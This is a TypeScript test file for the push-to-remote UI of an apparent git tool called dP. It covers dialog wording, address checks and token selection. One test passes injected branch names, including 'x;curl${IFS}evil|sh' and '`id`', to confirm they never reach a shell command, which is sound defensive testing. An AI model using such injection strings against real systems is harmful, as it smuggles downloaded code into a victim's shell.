/** Pushing from the History page (ui/src/common/pushText.ts): which buttons a project's line has, when a repository gets a line at all, the words of the two dialogs, the check of an address and the choice of a saved token. */

import { describe, expect, it } from "vitest";
import type { PushState, PushToken } from "../../src/shared/types.js";
import {
  addressProblem,
  ANSWERED,
  chosenToken,
  closeLabel,
  failedText,
  isQuiet,
  knownText,
  learnt,
  lineView,
  listText,
  LOOPBACK,
  proposedBy,
  pushButton,
  pushedText,
  PUSHING,
  showsPushLine,
  summaryText,
  testable,
  testResult,
  tokenChoice,
  tokenLabel,
} from "../../ui/src/common/pushText.js";
import { pullFirst } from "../../src/shared/pushWords.js";

const ADDRESS = "https://git.example.org/team/shop.git";
const state = (o: Partial<PushState> = {}): PushState => ({
  can: true,
  canAccept: false,
  refused: null,
  branch: "main",
  repository: { name: "shop", own: true },
  hasRemote: true,
  remote: { address: ADDRESS, accepted: true, credential: null },
  known: { commits: 2, other: 0 },
  lastPush: null,
  ...o,
});
const none = { hasRemote: false, remote: null };

describe("the line of a project", () => {
  it("offers a push to an accepted remote, and to change it", () => {
    expect(lineView(state())).toEqual({ push: true, remote: "Change remote…", accept: false, notAccepted: false, refused: null });
    expect(lineView(state(none)).remote).toBe("Set remote…");
    expect(lineView(state(none)).push).toBe(false);
  });

  it("has no push while nobody accepted the address, and lets those who may accept it", () => {
    const s = state({ remote: { address: ADDRESS, accepted: false, credential: null }, refused: { code: "not-accepted", reason: "No." } });
    expect(lineView(s)).toMatchObject({ push: false, notAccepted: true, accept: false, refused: null });
    expect(lineView({ ...s, canAccept: true }).accept).toBe(true);
  });

  it("keeps Push for programs nobody accepted, which the dialog shows", () => {
    expect(lineView(state({ refused: { code: "programs", reason: "Programs." } }))).toMatchObject({ push: true, refused: null });
  });

  it("says why no push can be made", () => {
    expect(lineView(state({ refused: { code: "detached", reason: "Not on a branch." } }))).toMatchObject({ push: false, remote: "Change remote…", refused: "Not on a branch." });
    expect(lineView(state({ can: false, refused: { code: "several", reason: "Two projects." } })).refused).toBe("Two projects.");
    expect(lineView(state({ refused: { code: "outside", reason: "Outside." } }))).toMatchObject({ push: false, remote: null, refused: "Outside." });
  });

  it("has no button for someone who may neither push nor accept, or on a read-only server", () => {
    const s = state({ can: false, remote: null, refused: { code: "read-only", reason: "Read-only." } });
    expect(lineView(s)).toEqual({ push: false, remote: null, accept: false, notAccepted: false, refused: null });
  });
});

describe("which projects get a line", () => {
  it("is quiet with nothing to push, nothing that waits and no problem", () => {
    expect(isQuiet(state({ known: { commits: 0, other: 0 } }))).toBe(true);
    expect(isQuiet(state(none))).toBe(true);
    expect(isQuiet(state())).toBe(false);
    expect(isQuiet(state({ known: null }))).toBe(false);
    expect(isQuiet(state({ ...none, proposed: { address: ADDRESS, by: "ann", at: "2026-12-01T00:00:00Z" } }))).toBe(false);
    expect(isQuiet(state({ remote: null, remoteProblem: "A folder.", known: { commits: 0, other: 0 } }))).toBe(false);
    expect(isQuiet(state({ remote: { address: ADDRESS, accepted: false, credential: null }, known: { commits: 0, other: 0 } }))).toBe(false);
  });

  it("shows always with one project, and a repository of several once", () => {
    const shared = state({ repository: { name: "work", own: false, projects: ["shop", "bank"] } });
    expect(showsPushLine("shop", shared, ["shop", "bank"])).toBe(true);
    expect(showsPushLine("bank", shared, ["shop", "bank"])).toBe(false);
    expect(showsPushLine("bank", shared, ["bank"])).toBe(true);
    // The model of "shop" cannot be read, so it is not on the page: the repository still has its line.
    expect(showsPushLine("bank", shared, ["bank", "till"])).toBe(true);
    expect(showsPushLine("shop", state(none), ["shop", "bank"])).toBe(false);
    expect(showsPushLine("shop", state(none), ["shop"])).toBe(true);
    expect(listText(["Shop", "Bank", "Cards"])).toBe("Shop, Bank and Cards");
    expect(listText(["Shop"])).toBe("Shop");
  });
});

describe("what is known without asking", () => {
  it("says only what dP knows", () => {
    expect(knownText(state())).toBe("2 commits not pushed, as of the last push or pull.");
    expect(knownText(state({ known: null }))).toBe("Nothing was pushed from here yet.");
    expect(knownText(state({ known: { commits: 0, other: 0 } }))).toBe("Everything was pushed, as of the last push or pull.");
    expect(knownText(state(none))).toBe("No remote is set, so dP does not push this history.");
    // No branch, or a repository that dp cannot look at: nothing is said of what was pushed.
    expect(knownText(state({ branch: null, known: null }))).toBe("This repository is on no branch, and dP pushes the branch it is on.");
    expect(knownText(state({ ...none, hasRemote: null, known: null }))).toBe("dP cannot tell where this history is pushed.");
  });

  it("keeps the button while another git job runs: the dialog asks anew", () => {
    const view = lineView(state({ refused: { code: "busy", reason: "dP is working in this repository." } }));
    expect(view).toMatchObject({ push: true, refused: "dP is working in this repository." });
  });
});

describe("an answer that did not come", () => {
  it("may be done all the same; a refusal of dP is not", async () => {
    // By a name that the type check does not follow: the page's own files import without endings.
    const api = "../../ui/src/api.js";
    const { ApiError, mayBeDone } = await import(api);
    expect(mayBeDone(new TypeError("Failed to fetch"))).toBe(true);
    expect(mayBeDone(new ApiError("Gateway time-out", 504))).toBe(true);
    expect(mayBeDone(new ApiError("You need `push` here", 403))).toBe(false);
    expect(mayBeDone(new ApiError("Something changed", 409, [], { code: "changed" }))).toBe(false);
  });
});

describe("the words of the push", () => {
  it("counts what would go", () => {
    expect(summaryText(5)).toBe("5 commits not pushed.");
    expect(summaryText(0)).toBe("The remote has all of these commits already, on another branch. A push adds them to this one.");
    expect([pushButton(1), pushButton(4), pushButton(0)]).toEqual(["Push 1 commit", "Push 4 commits", "Push the branch"]);
  });

  it("says what went, to where, and with which token", () => {
    const push = { address: ADDRESS, branch: "main", sha: "a".repeat(40), commits: 2, first: false, token: null };
    expect(pushedText(push)).toBe(`Pushed 2 commits to main at ${ADDRESS}.`);
    expect(pushedText({ ...push, commits: 1, first: true, token: "forge" })).toBe(
      `Pushed 1 commit to main at ${ADDRESS}, which did not have this branch before. The remote took the saved token "forge".`,
    );
    expect(pushedText({ ...push, commits: 0 })).toBe(`Pushed main to ${ADDRESS}. It had the commits already, on another branch.`);
  });

  it("puts a branch in a command only when it is no more than a name", () => {
    expect(pullFirst("feature/a-1.x")).toBe("The remote has commits this project does not have. Pull first (git pull origin feature/a-1.x in the project folder), then push again.");
    for (const odd of ["x;curl${IFS}evil|sh", "`id`", "-f", "a b"])
      expect(pullFirst(odd)).toBe("The remote has commits this project does not have. Pull first (git pull, with this branch, in the project folder), then push again.");
  });

  it("does not say dP did not push where nobody knows, or where nothing failed", () => {
    expect(failedText("hook", "The hook said no.")).toBe("dP did not push. The hook said no.");
    expect(failedText("unclear", "Look at the remote.")).toBe("Look at the remote.");
    expect(failedText("up-to-date", "Nothing to push.")).toBe("Nothing to push.");
  });

  it("has no Cancel while git pushes: closing the dialog stops nothing, and that is said", () => {
    expect(closeLabel({ pushing: true, plain: false })).toBe("Close");
    expect(closeLabel({ pushing: false, plain: true })).toBe("Close");
    expect(closeLabel({ pushing: false, plain: false })).toBe("Cancel");
    expect(PUSHING).toContain("If you close this, the push goes on, and a notice says how it ended.");
  });

  it("knows when the remote said more than the line does", () => {
    const [nothing, two, all] = [state({ known: null }), state(), state({ known: { commits: 0, other: 0 } })];
    expect([learnt(nothing, all), learnt(two, all), learnt(two, state({ known: { commits: 2, other: 1 } }))]).toEqual([true, true, true]);
    expect([learnt(nothing, nothing), learnt(two, state()), learnt(all, state({ known: { commits: 0, other: 0 } }))]).toEqual([false, false, false]);
  });

  it("says who proposed an address", () => {
    expect(proposedBy("ann", "2 days ago")).toBe("Proposed by ann, 2 days ago:");
    expect(proposedBy(null, "just now")).toBe("Proposed just now:");
  });

  it("says what a test of the connection found", () => {
    expect(testResult({ ok: true, address: ADDRESS, branch: "main", commits: 0, other: 0, first: false, list: [], of: "x" })).toEqual({ answered: true, text: ANSWERED });
    expect(testResult({ ok: false, code: "ahead", reason: "Pull first." })).toEqual({ answered: true, text: "The remote answered. Pull first." });
    expect(testResult({ ok: false, code: "unreachable", reason: "No answer.", output: "fatal" })).toEqual({ answered: false, text: "No answer.", output: "fatal" });
  });
});

describe("the address in the remote dialog", () => {
  const s = state(none);

  it("is checked as it is read by the server", () => {
    expect(addressProblem(ADDRESS, s)).toBeNull();
    expect(addressProblem("", s, true)).toBeNull();
    expect(addressProblem("", s)).toBe("Write the address of the remote.");
    expect(addressProblem("/srv/git/shop", s, true)).toContain("https and ssh");
  });

  it("of this computer is for the terminal alone, but an accepted one is not marked", () => {
    const local = "https://localhost:8443/shop.git";
    expect(addressProblem(local, s)).toBe(LOOPBACK);
    const accepted = state({ remote: { address: local, accepted: true, credential: null } });
    expect(addressProblem(local, accepted, true)).toBeNull();
    expect(addressProblem(local, accepted)).toBe(LOOPBACK);
  });
});

describe("Test connection", () => {
  const work = state({ remote: { address: ADDRESS, accepted: true, credential: "work" } });

  it("is for the accepted address with the token that is set: another choice has to be set first", () => {
    expect(testable(work, ` ${ADDRESS} `, null)).toBe("yes");
    expect(testable(work, ADDRESS, "")).toBe("set-first");
    expect(testable(work, ADDRESS, "other")).toBe("set-first");
    expect(testable(work, ADDRESS, "work"), "chosen back").toBe("yes");
    expect(testable(state(), ADDRESS, "work"), "none is set").toBe("set-first");
    expect(testable(state(), ADDRESS, "")).toBe("yes");
  });

  it("is not there for another address, one that nobody accepted, or someone who may not push", () => {
    expect(testable(work, "https://git.example.org/team/new.git", "other")).toBe("no");
    expect(testable(state({ remote: { address: ADDRESS, accepted: false, credential: null } }), ADDRESS, null)).toBe("no");
    expect(testable({ ...work, can: false }, ADDRESS, "other")).toBe("no");
  });
});

describe("the saved token of an address", () => {
  const tokens: PushToken[] = [
    { name: "work", host: "git.example.org", locked: false },
    { name: "old", host: "git.example.org", locked: true },
    { name: "other", host: "git.example.org:8443", locked: false },
  ];
  const s = state({ remote: { address: ADDRESS, accepted: true, credential: "work" } });

  it("is one for the address's host and port, and none for ssh", () => {
    const c = tokenChoice(tokens, ADDRESS);
    expect(c.kind === "choose" && c.tokens.map((t) => t.name)).toEqual(["work", "old"]);
    expect(tokenChoice(tokens, "git@git.example.org:team/shop.git")).toEqual({ kind: "ssh" });
    expect(tokenChoice(tokens, "https://else.example.org/a")).toEqual({ kind: "none", host: "else.example.org" });
    expect(tokenChoice(tokens, "nonsense")).toEqual({ kind: "unknown" });
    expect(tokenLabel(tokens[1]!)).toBe("old (locked: cannot be opened here)");
  });

  it("starts as none, or as what the accepted address has, and is never a locked one", () => {
    const c = tokenChoice(tokens, ADDRESS);
    expect(chosenToken(c, null, s, ADDRESS)).toBe("work");
    expect(chosenToken(c, "", s, ADDRESS)).toBe("");
    expect(chosenToken(c, "old", s, ADDRESS)).toBe("");
    expect(chosenToken(c, "other", s, ADDRESS)).toBe("");
    const moved = "https://git.example.org/team/new.git";
    expect(chosenToken(tokenChoice(tokens, moved), null, s, moved)).toBe("");
  });
});
